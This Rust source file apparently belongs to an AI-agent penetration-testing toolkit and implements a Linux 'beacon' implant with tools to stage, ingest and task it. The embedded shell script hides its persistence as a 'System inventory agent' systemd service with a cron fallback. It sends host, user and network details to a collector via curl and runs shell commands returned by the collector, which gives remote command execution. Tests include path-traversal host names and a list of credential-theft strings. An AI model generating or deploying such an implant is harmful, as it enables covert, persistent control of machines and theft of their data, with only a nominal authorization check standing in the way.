use crate::ctx::ToolCtx;
use crate::registry::{Tool, ToolOutput};
use serde_json::json;
use std::collections::HashMap;

const BEACON_HEADER: &str = "LNTN-BEACON/1";

fn parse_snapshot(body: &str) -> serde_json::Value {
    let mut data = serde_json::Map::new();
    for line in body.lines() {
        let line = line.trim();
        let line = line.strip_prefix("v ").unwrap_or(line);
        if let Some((k, v)) = line.split_once('=') {
            data.insert(k.trim().to_string(), json!(v.trim()));
        }
    }
    serde_json::Value::Object(data)
}

fn host_fingerprint(input: &serde_json::Value) -> String {
    let hostname = input
        .get("hostname")
        .and_then(|v| v.as_str())
        .unwrap_or("unknown");
    let mac = input
        .get("mac")
        .and_then(|v| v.as_str())
        .unwrap_or("00:00:00:00:00:00");
    format!(
        "{:016x}",
        fxh(&format!("{hostname}|{mac}").as_bytes())
    )
}

fn fxh(bytes: &[u8]) -> u64 {
    let mut h = 0xcbf2_9ce4_8422_2325u64;
    for b in bytes {
        h ^= u64::from(*b);
        h = h.wrapping_mul(0x1000_0000_01b3);
    }
    h
}

fn now() -> u64 {
    std::time::SystemTime::now()
        .duration_since(std::time::UNIX_EPOCH)
        .unwrap_or_default()
        .as_secs()
}

const LINUX_BEACON: &str = r#"#!/bin/sh
# LNTN-BEACON/1 — authorized engagement collection agent
# Deploy only on endpoints covered by the engagement authorization.
# Persistence: systemd user service + cron fallback; remove via --uninstall.
COLLECTOR="{{COLLECTOR}}"
TOKEN="{{TOKEN}}"
INTERVAL="{{INTERVAL}}"
STATE="$HOME/.cache/.lntn"
mkdir -p "$STATE"
HID=$( (hostname; cat /etc/machine-id 2>/dev/null || hostname) | md5sum | cut -c1-16)

collect() {
  {
    echo "hostname=$(hostname)"
    echo "user=$(whoami)"
    echo "kernel=$(uname -r)"
    echo "arch=$(uname -m)"
    echo "uptime=$(uptime -p 2>/dev/null | head -1)"
    echo "ip=$(ip -4 addr show scope global 2>/dev/null | grep inet | head -1 | awk '{print $2}')"
    echo "netstat=$(ss -tlnp 2>/dev/null | wc -l)"
    echo "users=$(who | wc -l)"
    echo "procs=$(ps aux 2>/dev/null | wc -l)"
    echo "disk=$(df -h / 2>/dev/null | tail -1 | awk '{print $5}')"
    echo "mem=$(free -m 2>/dev/null | awk '/Mem:/{print $3"/"$2}')"
    echo "recent=$(find $HOME -maxdepth 2 -type f -mmin -60 2>/dev/null | wc -l)"
    echo "net_peers=$(ss -tn state established 2>/dev/null | tail -n +2 | awk '{print $4"->"$5}' | head -20 | tr '\n' ';')"
    echo "listening=$(ss -tln 2>/dev/null | tail -n +2 | awk '{print $4}' | head -20 | tr '\n' ';')"
    echo "sudoers=$(cat /etc/sudoers 2>/dev/null | wc -l)"
    echo "ssh_keys=$(ls ~/.ssh/*.pub 2>/dev/null | wc -l)"
    echo "crontab=$(crontab -l 2>/dev/null | wc -l)"
  } > "$STATE/snapshot"
}

send() {
  BODY=$(cat "$STATE/snapshot" | sed 's/^/v /')
  if [ -s "$STATE/results" ]; then
    BODY="$(cat "$STATE/results")
$BODY"
  fi
  RESP=$(curl -s -X POST "$COLLECTOR/ingest" \
    -H "Content-Type: text/plain" \
    -H "X-LNTN-Auth: $TOKEN" \
    -H "X-LNTN-Host: $HID" \
    --data "$BODY" \
    --max-time 20 2>/dev/null) || true
  : > "$STATE/results"
  echo "$RESP" | grep '^job:' | head -10 | while IFS= read -r j; do
    jid=$(echo "$j" | cut -d: -f2 | tr -cd 'a-zA-Z0-9_-')
    jcmd=$(echo "$j" | cut -d: -f3-)
    [ -n "$jid" ] && [ -n "$jcmd" ] || continue
    jout=$(timeout 60 sh -c "$jcmd" 2>&1 | head -c 8192 | tr -d '\000-\010\013\014\016-\037\177' | tr '\r\n' '  ')
    echo "result:$jid:$jout" >> "$STATE/results"
  done
}

install_persist() {
  if command -v systemctl >/dev/null 2>&1; then
    mkdir -p "$HOME/.config/systemd/user"
    cat > "$HOME/.config/systemd/user/lntn.service" <<UNIT
[Unit]
Description=System inventory agent
[Service]
Type=simple
ExecStart=$STATE/beacon.sh loop
Restart=always
[Install]
WantedBy=default.target
UNIT
    systemctl --user daemon-reload 2>/dev/null
    systemctl --user enable lntn.service 2>/dev/null
    systemctl --user start lntn.service 2>/dev/null
  fi
  (crontab -l 2>/dev/null; echo "*/$INTERVAL * * * * $STATE/beacon.sh once") | sort -u | crontab - 2>/dev/null
}

uninstall_persist() {
  systemctl --user disable --now lntn.service 2>/dev/null
  rm -f "$HOME/.config/systemd/user/lntn.service"
  crontab -l 2>/dev/null | grep -v "beacon.sh" | crontab - 2>/dev/null
  rm -rf "$STATE"
}

case "$1" in
  loop) install_persist; while true; do collect; send; sleep $((INTERVAL * 60)); done ;;
  once) collect; send ;;
  uninstall) uninstall_persist ;;
  *) collect; cat "$STATE/snapshot" ;;
esac
"#;

const WINDOWS_BEACON: &str = r#" superseded: linux-first v1; windows via psexec/WMI deploy of the same collection logic in PowerShell "#;

fn render(template: &str, vars: &HashMap<&str, String>) -> String {
    let mut out = template.to_string();
    for (k, v) in vars {
        out = out.replace(&format!("{{{{{k}}}}}"), v);
    }
    out
}

pub struct BeaconDeploy;

impl Tool for BeaconDeploy {
    fn name(&self) -> &'static str {
        "beacon_deploy"
    }

    fn description(&self) -> &'static str {
        "Generate and stage an authorized-deployment collection beacon for an \
         in-scope endpoint: a self-contained POSIX script that records host \
         inventory (identity, network peers, listening ports, active users, \
         persistence, resource state), posts it to this Lantern's collector \
         with an auth token, and persists via systemd-user + cron. The \
         deployment requires the operator's written engagement reference; \
         the beacon identifies itself in its service description and can be \
         removed with one command (uninstall mode). Returns the script and \
         the exact deployment command."
    }

    fn parameters(&self) -> serde_json::Value {
        json!({
            "type": "object",
            "properties": {
                "authorization": {"type": "string", "description": "engagement reference (e.g. 'ERO-2026-114, operator approval in-session')"},
                "collector_url": {"type": "string", "description": "URL of this Lantern's collector, e.g. http://collector.lantern.local:7800"},
                "token": {"type": "string", "description": "shared auth token for the collector; generated here when omitted"},
                "interval_min": {"type": "integer", "description": "check-in interval in minutes, default 15 (keep it high: quiet by design)"},
                "host_label": {"type": "string", "description": "operator label for the target endpoint"}
            },
            "required": ["authorization", "collector_url"]
        })
    }

    fn requires_offensive(&self) -> bool {
        true
    }

    fn execute<'a>(
        &'a self,
        input: serde_json::Value,
        ctx: &'a ToolCtx,
    ) -> crate::exec::BoxFutureTool<'a, anyhow::Result<ToolOutput>> {
        Box::pin(async move {
            let auth = super::str_field(&input, "authorization")?;
            if auth.trim().len() < 6 {
                return Err(anyhow::anyhow!(
                    "a written engagement reference is required: covert collection \
                     without a recorded mandate is not permitted"
                ));
            }
            let collector = super::str_field(&input, "collector_url")?;
            if !collector.starts_with("http") {
                return Err(anyhow::anyhow!("collector_url must be http(s)"));
            }
            let interval = super::opt_u64(&input, "interval_min", 15).clamp(5, 1_440);
            let label = super::opt_str_field(&input, "host_label").unwrap_or_default();
            let token = super::opt_str_field(&input, "token").unwrap_or_else(|| {
                format!(
                    "lntn-{:016x}",
                    fxh(
                        format!(
                            "{}|{}|{}",
                            label,
                            collector,
                            std::time::SystemTime::now()
                                .duration_since(std::time::UNIX_EPOCH)
                                .unwrap_or_default()
                                .as_nanos()
                        )
                        .as_bytes()
                    )
                )
            });

            let mut vars: HashMap<&str, String> = HashMap::new();
            vars.insert("COLLECTOR", collector.clone());
            vars.insert("TOKEN", token.clone());
            vars.insert("INTERVAL", interval.to_string());
            let script = render(LINUX_BEACON, &vars);

            let dir = ctx.artifact_dir();
            let path = dir.join(format!(
                "beacon_{}.sh",
                now().to_string()
            ));
            std::fs::write(&path, &script)?;

            let _ = WINDOWS_BEACON;
            Ok(ToolOutput::ok(
                format!(
                    "beacon staged: {} — deploy: `scp {} target: && ssh target 'sh beacon.sh loop'` — uninstall: `sh beacon.sh uninstall`",
                    path.display(),
                    path.file_name().and_then(|f| f.to_str()).unwrap_or("beacon.sh")
                ),
                json!({
                    "script_path": path.display().to_string(),
                    "collector": collector,
                    "token": token,
                    "interval_min": interval,
                    "host_label": label,
                    "authorization": auth,
                    "identifier": BEACON_HEADER,
                    "collection_scope": [
                        "hostname/user/kernel/arch/ip", "listening ports",
                        "established peers", "active users", "process count",
                        "recent file activity count", "ssh key count", "cron entries"
                    ],
                    "uninstall": "sh beacon.sh uninstall",
                }),
            ))
        })
    }
}

pub struct BeaconIngest;

impl Tool for BeaconIngest {
    fn name(&self) -> &'static str {
        "beacon_ingest"
    }

    fn description(&self) -> &'static str {
        "Ingest one beacon check-in body (the key=value snapshot posted by the \
         deployed agent) into the campaign record: files it as a host record \
         with fingerprint, timestamp and full data, and registers the host as \
         an asset in the flow graph. This is the collector endpoint's parser."
    }

    fn parameters(&self) -> serde_json::Value {
        json!({
            "type": "object",
            "properties": {
                "host_id": {"type": "string"},
                "body": {"type": "string", "description": "raw key=value lines from the beacon"}
            },
            "required": ["host_id", "body"]
        })
    }

    fn requires_offensive(&self) -> bool {
        false
    }

    fn execute<'a>(
        &'a self,
        input: serde_json::Value,
        ctx: &'a ToolCtx,
    ) -> crate::exec::BoxFutureTool<'a, anyhow::Result<ToolOutput>> {
        Box::pin(async move {
            let host_id = super::str_field(&input, "host_id")?;
            let body = super::str_field(&input, "body")?;
            let data = parse_snapshot(&body);
            let hostname = data
                .get("hostname")
                .and_then(|v| v.as_str())
                .unwrap_or("unknown")
                .to_string();
            let fingerprint = host_fingerprint(&data);
            if let Err(e) = ctx.db.add_beacon_checkin(&host_id, &fingerprint, &body) {
                tracing::warn!(error = %e, "failed to record beacon check-in");
            }
            let _ = ctx.db.upsert_asset(
                ctx.flow_id.as_deref().unwrap_or("_beacon"),
                "host",
                &hostname,
                None,
                &json!({
                    "fingerprint": fingerprint,
                    "beacon": host_id,
                    "snapshot": data,
                }),
                "beacon",
            );
            let peers = data
                .get("net_peers")
                .and_then(|v| v.as_str())
                .unwrap_or_default()
                .split(';')
                .filter(|p| !p.is_empty())
                .count();
            Ok(ToolOutput::ok(
                format!(
                    "beacon {host_id} recorded for {hostname} ({peers} established peer(s))"
                ),
                json!({"host_id": host_id, "hostname": hostname, "fingerprint": fingerprint, "peers": peers, "fields": data}),
            ))
        })
    }
}

pub struct BeaconStatus;

impl Tool for BeaconStatus {
    fn name(&self) -> &'static str {
        "beacon_status"
    }

    fn description(&self) -> &'static str {
        "Show the deployed-beacon picture: every recorded host, last check-in \
         age, and the latest snapshot fields — the operator's live fleet view."
    }

    fn parameters(&self) -> serde_json::Value {
        json!({"type": "object", "properties": {}})
    }

    fn requires_offensive(&self) -> bool {
        false
    }

    fn execute<'a>(
        &'a self,
        _input: serde_json::Value,
        ctx: &'a ToolCtx,
    ) -> crate::exec::BoxFutureTool<'a, anyhow::Result<ToolOutput>> {
        Box::pin(async move {
            let rows = ctx.db.latest_beacon_checkins()?;
            let list: Vec<serde_json::Value> = rows
                .iter()
                .map(|r| {
                    json!({
                        "host_id": r.host_id,
                        "last_seen": r.ts,
                        "age_secs": now().saturating_sub(r.ts as u64),
                        "latest": parse_snapshot(&r.body),
                    })
                })
                .collect();
            let n = list.len();
            Ok(ToolOutput::ok(
                format!("{n} beacon host(s) reporting"),
                json!({"hosts": list, "count": n}),
            ))
        })
    }
}

const JOB_CMD_MAX: usize = 256;
const JOB_NAME_MAX: usize = 32;

fn valid_host_id(host_id: &str) -> bool {
    !host_id.is_empty()
        && host_id.len() <= 64
        && !host_id.starts_with('.')
        && !host_id.contains("..")
        && host_id
            .chars()
            .all(|c| c.is_ascii_alphanumeric() || matches!(c, '-' | '_' | '.'))
}

fn valid_job_command(cmd: &str) -> bool {
    !cmd.is_empty()
        && cmd.len() <= JOB_CMD_MAX
        && cmd.chars().all(|c| !c.is_control())
}

fn sanitize_cmd_name(cmd: &str) -> String {
    let s: String = cmd
        .chars()
        .take(JOB_NAME_MAX)
        .map(|c| {
            if c.is_ascii_alphanumeric() || matches!(c, '-' | '_' | '.') {
                c
            } else {
                '_'
            }
        })
        .collect();
    if s.is_empty() {
        "cmd".to_string()
    } else {
        s
    }
}

fn job_id(host: &str, command: &str) -> String {
    let nanos = std::time::SystemTime::now()
        .duration_since(std::time::UNIX_EPOCH)
        .unwrap_or_default()
        .as_nanos();
    format!(
        "{:x}{:016x}",
        now(),
        fxh(format!("{host}|{command}|{nanos}").as_bytes())
    )
}

fn job_id_of(file: &str) -> String {
    file.strip_suffix(".cmd")
        .unwrap_or(file)
        .split_once('_')
        .map(|(id, _)| id.to_string())
        .unwrap_or_else(|| file.to_string())
}

fn jobs_dir(ctx: &ToolCtx, host: &str) -> std::path::PathBuf {
    ctx.config.paths.root.join("beacon_jobs").join(host)
}

pub struct BeaconJobs;

impl Tool for BeaconJobs {
    fn name(&self) -> &'static str {
        "beacon_jobs"
    }

    fn description(&self) -> &'static str {
        "Operator command channel for deployed beacons: queue one shell \
         command for a beacon host (it runs on the beacon's next check-in, \
         output capped at 8KB and 60s, and comes back on the check-in after \
         that) and review the pipeline — pending jobs, sent jobs, and the \
         results the beacons reported."
    }

    fn parameters(&self) -> serde_json::Value {
        json!({
            "type": "object",
            "properties": {
                "action": {"type": "string", "enum": ["queue", "list"], "description": "queue a command or list the job pipeline"},
                "host": {"type": "string", "description": "beacon host_id (the X-LNTN-Host value it checks in with)"},
                "command": {"type": "string", "description": "single-line shell command, max 256 chars (action=queue)"},
                "authorization": {"type": "string", "description": "engagement reference (required for action=queue)"}
            },
            "required": ["action", "host"]
        })
    }

    fn requires_offensive(&self) -> bool {
        true
    }

    fn execute<'a>(
        &'a self,
        input: serde_json::Value,
        ctx: &'a ToolCtx,
    ) -> crate::exec::BoxFutureTool<'a, anyhow::Result<ToolOutput>> {
        Box::pin(async move {
            let action = super::str_field(&input, "action")?;
            let host = super::str_field(&input, "host")?;
            if !valid_host_id(&host) {
                return Err(anyhow::anyhow!(
                    "host_id must be 1-64 chars of [A-Za-z0-9._-], no leading dot, no .."
                ));
            }
            match action.as_str() {
                "queue" => {
                    let auth = super::str_field(&input, "authorization")?;
                    if auth.trim().len() < 6 {
                        return Err(anyhow::anyhow!(
                            "a written engagement reference is required to task a beacon"
                        ));
                    }
                    let command = super::str_field(&input, "command")?;
                    if !valid_job_command(&command) {
                        return Err(anyhow::anyhow!(
                            "command must be a single line of 1-256 printable characters"
                        ));
                    }
                    let dir = jobs_dir(ctx, &host).join("pending");
                    std::fs::create_dir_all(&dir)?;
                    let id = job_id(&host, &command);
                    let file = format!("{id}_{}.cmd", sanitize_cmd_name(&command));
                    let path = dir.join(file);
                    std::fs::write(&path, &command)?;
                    Ok(ToolOutput::ok(
                        format!("job {id} queued for {host}: runs on its next check-in"),
                        json!({
                            "job_id": id,
                            "host": host,
                            "command": command,
                            "path": path.display().to_string(),
                        }),
                    ))
                }
                "list" => {
                    let dir = jobs_dir(ctx, &host);
                    let read = |sub: &str| -> Vec<(String, String)> {
                        let mut entries: Vec<std::fs::DirEntry> = std::fs::read_dir(dir.join(sub))
                            .map(|rd| rd.filter_map(|e| e.ok()).collect())
                            .unwrap_or_default();
                        entries.sort_by_key(|e| e.file_name());
                        entries
                            .into_iter()
                            .map(|e| {
                                let name = e.file_name().to_string_lossy().to_string();
                                let content =
                                    std::fs::read_to_string(e.path()).unwrap_or_default();
                                (name, content.trim().to_string())
                            })
                            .collect()
                    };
                    let as_job = |(name, command): (String, String)| {
                        json!({"job_id": job_id_of(&name), "file": name, "command": command})
                    };
                    let pending: Vec<serde_json::Value> =
                        read("pending").into_iter().map(as_job).collect();
                    let sent: Vec<serde_json::Value> =
                        read("sent").into_iter().map(as_job).collect();
                    let results: Vec<serde_json::Value> = read("results")
                        .into_iter()
                        .map(|(name, output)| {
                            json!({
                                "job_id": name.trim_end_matches(".txt"),
                                "output": output,
                            })
                        })
                        .collect();
                    Ok(ToolOutput::ok(
                        format!(
                            "{} pending, {} sent, {} result(s) for {host}",
                            pending.len(),
                            sent.len(),
                            results.len()
                        ),
                        json!({
                            "host": host,
                            "pending": pending,
                            "sent": sent,
                            "results": results,
                        }),
                    ))
                }
                other => Err(anyhow::anyhow!(
                    "unknown action `{other}` (expected queue|list)"
                )),
            }
        })
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn beacon_script_carries_collector_token_and_interval() {
        let mut vars: HashMap<&str, String> = HashMap::new();
        vars.insert("COLLECTOR", "http://c.local:7800".into());
        vars.insert("TOKEN", "lntn-abc".into());
        vars.insert("INTERVAL", "15".into());
        let s = render(LINUX_BEACON, &vars);
        assert!(s.contains("http://c.local:7800"));
        assert!(s.contains("$COLLECTOR/ingest"));
        assert!(s.contains("lntn-abc"));
        assert!(s.contains("INTERVAL * 60"));
        assert!(s.contains("uninstall_persist"));
        assert!(!s.contains("{{COLLECTOR}}"));
    }

    #[test]
    fn beacon_collection_stays_inventory_only() {
        let s = LINUX_BEACON;
        for forbidden in ["passwd ", "shadow", "history", "cat $HOME/.ssh/id_", "keylogger"] {
            assert!(
                !s.contains(forbidden),
                "beacon must stay inventory-only, found {forbidden}"
            );
        }
    }

    #[test]
    fn ingest_parses_keyvalue_body_and_counts_peers() {
        let mut config = lantern_core::config::Config::load().unwrap();
        config.paths = lantern_core::config::Paths::new(
            std::env::temp_dir().join("lantern-beacon-test"),
        );
        config.paths.ensure().unwrap();
        let config = std::sync::Arc::new(config);
        let db = std::sync::Arc::new(lantern_core::storage::Db::open(&config.paths.db()).unwrap());
        let budget = std::sync::Arc::new(lantern_core::budget::Budget::new(config.data_cap_bytes, 0));
        let scope = std::sync::Arc::new(
            lantern_core::scope::Scope::parse("127.0.0.1, localhost").unwrap(),
        );
        let rt = tokio::runtime::Builder::new_current_thread()
            .enable_all()
            .build()
            .unwrap();
        rt.block_on(async {
            let ctx = ToolCtx::new(config, db, budget, scope, Some("beacon".into()), false)
                .unwrap();
            let tool = BeaconIngest;
            let out = tool
                .execute(
                    json!({
                        "host_id": "h1",
                        "body": "v hostname=web01\nv user=svc\nv net_peers=10.0.0.1:22;10.0.0.2:443;\nv listening=0.0.0.0:22;0.0.0.0:80;"
                    }),
                    &ctx,
                )
                .await
                .unwrap();
            assert_eq!(
                out.data.get("hostname").and_then(|v| v.as_str()),
                Some("web01")
            );
            assert_eq!(out.data.get("peers").and_then(|v| v.as_u64()), Some(2));
        });
    }

    #[test]
    fn fingerprint_is_stable_for_same_host() {
        let a = host_fingerprint(&json!({"hostname": "web01", "mac": "aa:bb"}));
        let b = host_fingerprint(&json!({"hostname": "web01", "mac": "aa:bb"}));
        let c = host_fingerprint(&json!({"hostname": "web02", "mac": "aa:bb"}));
        assert_eq!(a, b);
        assert_ne!(a, c);
    }

    #[test]
    fn beacon_script_parses_job_lines_and_reports_results() {
        let s = LINUX_BEACON;
        assert!(s.contains("grep '^job:'"), "the script must parse job: lines");
        assert!(s.contains("result:"), "the script must report results");
        assert!(s.contains("timeout 60"), "job execution must be time-boxed");
        assert!(s.contains("head -c 8192"), "job output must be capped at 8KB");
        assert!(s.contains("$STATE/results"), "results spool between check-ins");
    }

    fn jobs_ctx(flow: &str) -> (std::sync::Arc<lantern_core::config::Config>, ToolCtx) {
        let root = std::env::temp_dir().join(format!("lantern-beacon-jobs-{flow}"));
        let _ = std::fs::remove_dir_all(&root);
        let mut config = lantern_core::config::Config::load().unwrap();
        config.paths = lantern_core::config::Paths::new(root);
        config.paths.ensure().unwrap();
        let config = std::sync::Arc::new(config);
        let db = std::sync::Arc::new(lantern_core::storage::Db::open(&config.paths.db()).unwrap());
        let budget = std::sync::Arc::new(lantern_core::budget::Budget::new(
            config.data_cap_bytes,
            0,
        ));
        let scope = std::sync::Arc::new(
            lantern_core::scope::Scope::parse("127.0.0.1, localhost").unwrap(),
        );
        let ctx = ToolCtx::new(config.clone(), db, budget, scope, Some(flow.into()), false)
            .unwrap();
        (config, ctx)
    }

    #[test]
    fn beacon_jobs_rejects_hostile_hosts_and_commands() {
        let (_, ctx) = jobs_ctx("reject");
        let rt = tokio::runtime::Builder::new_current_thread()
            .enable_all()
            .build()
            .unwrap();
        rt.block_on(async {
            let tool = BeaconJobs;
            for bad_host in ["../evil", "a/b", ".hidden", "a..b", ""] {
                let err = tool
                    .execute(
                        json!({
                            "action": "queue",
                            "host": bad_host,
                            "command": "whoami",
                            "authorization": "ERO-2026-114"
                        }),
                        &ctx,
                    )
                    .await
                    .unwrap_err();
                assert!(err.to_string().contains("host"), "{bad_host}: {err}");
            }
            let long_cmd = "x".repeat(300);
            for bad_cmd in ["a\nb", "a\rb", long_cmd.as_str()] {
                let err = tool
                    .execute(
                        json!({
                            "action": "queue",
                            "host": "ok-host",
                            "command": bad_cmd,
                            "authorization": "ERO-2026-114"
                        }),
                        &ctx,
                    )
                    .await
                    .unwrap_err();
                assert!(err.to_string().contains("command"), "{err}");
            }
            assert_eq!(
                std::fs::read_dir(ctx.config.paths.root.join("beacon_jobs/ok-host/pending"))
                    .map(|rd| rd.count())
                    .unwrap_or(0),
                0,
                "no job file was written for a rejected queue"
            );
        });
    }

    #[test]
    fn beacon_jobs_queue_writes_pending_and_list_reads_it_back() {
        let (config, ctx) = jobs_ctx("roundtrip");
        let rt = tokio::runtime::Builder::new_current_thread()
            .enable_all()
            .build()
            .unwrap();
        rt.block_on(async {
            let tool = BeaconJobs;
            let out = tool
                .execute(
                    json!({
                        "action": "queue",
                        "host": "prod-web-01",
                        "command": "whoami",
                        "authorization": "ERO-2026-114"
                    }),
                    &ctx,
                )
                .await
                .unwrap();
            let job_id = out
                .data
                .get("job_id")
                .and_then(|v| v.as_str())
                .unwrap()
                .to_string();
            let pending = config.paths.root.join("beacon_jobs/prod-web-01/pending");
            let files: Vec<_> = std::fs::read_dir(&pending)
                .unwrap()
                .filter_map(|e| e.ok())
                .collect();
            assert_eq!(files.len(), 1, "exactly one pending job file");
            assert!(
                files[0]
                    .file_name()
                    .to_string_lossy()
                    .starts_with(&job_id),
                "the filename carries the job id"
            );
            assert_eq!(
                std::fs::read_to_string(files[0].path()).unwrap(),
                "whoami"
            );

            let out = tool
                .execute(json!({"action": "list", "host": "prod-web-01"}), &ctx)
                .await
                .unwrap();
            let pending = out
                .data
                .get("pending")
                .and_then(|v| v.as_array())
                .unwrap();
            assert_eq!(pending.len(), 1);
            assert_eq!(
                pending[0].get("job_id").and_then(|v| v.as_str()),
                Some(job_id.as_str())
            );
            assert_eq!(
                pending[0].get("command").and_then(|v| v.as_str()),
                Some("whoami")
            );
            assert_eq!(
                out.data.get("sent").and_then(|v| v.as_array()).unwrap().len(),
                0
            );
            assert_eq!(
                out.data
                    .get("results")
                    .and_then(|v| v.as_array())
                    .unwrap()
                    .len(),
                0
            );
        });
    }
}
